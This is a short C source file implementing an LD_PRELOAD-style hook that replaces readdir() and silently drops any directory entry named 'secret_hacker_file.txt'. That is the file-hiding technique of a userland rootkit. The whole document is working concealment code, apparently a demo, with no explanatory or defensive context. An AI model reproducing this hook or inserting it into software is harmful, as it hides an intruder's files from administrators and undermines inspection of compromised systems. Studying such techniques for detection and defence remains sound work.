#define _GNU_SOURCE // needed for RTLD_NEXT to work
#include <dirent.h> //for data structures dirent and DIR
#include <dlfcn.h>  //dynamic linking functions
#include <stdio.h>
#include <string.h>

typedef struct dirent *(*orig_readdir_func_type)(DIR *dirp);

struct dirent *readdir(DIR *dirp) {
  orig_readdir_func_type orig_readdir;
  struct dirent *dir_entry;

  orig_readdir = (orig_readdir_func_type)dlsym(RTLD_NEXT, "readdir");

  while (1) {
    dir_entry = orig_readdir(dirp);

    if (dir_entry == NULL) {
      break;
    }

    if (strcmp(dir_entry->d_name, "secret_hacker_file.txt") == 0) {
      continue;
    }

    break;
  }

  return dir_entry;
}
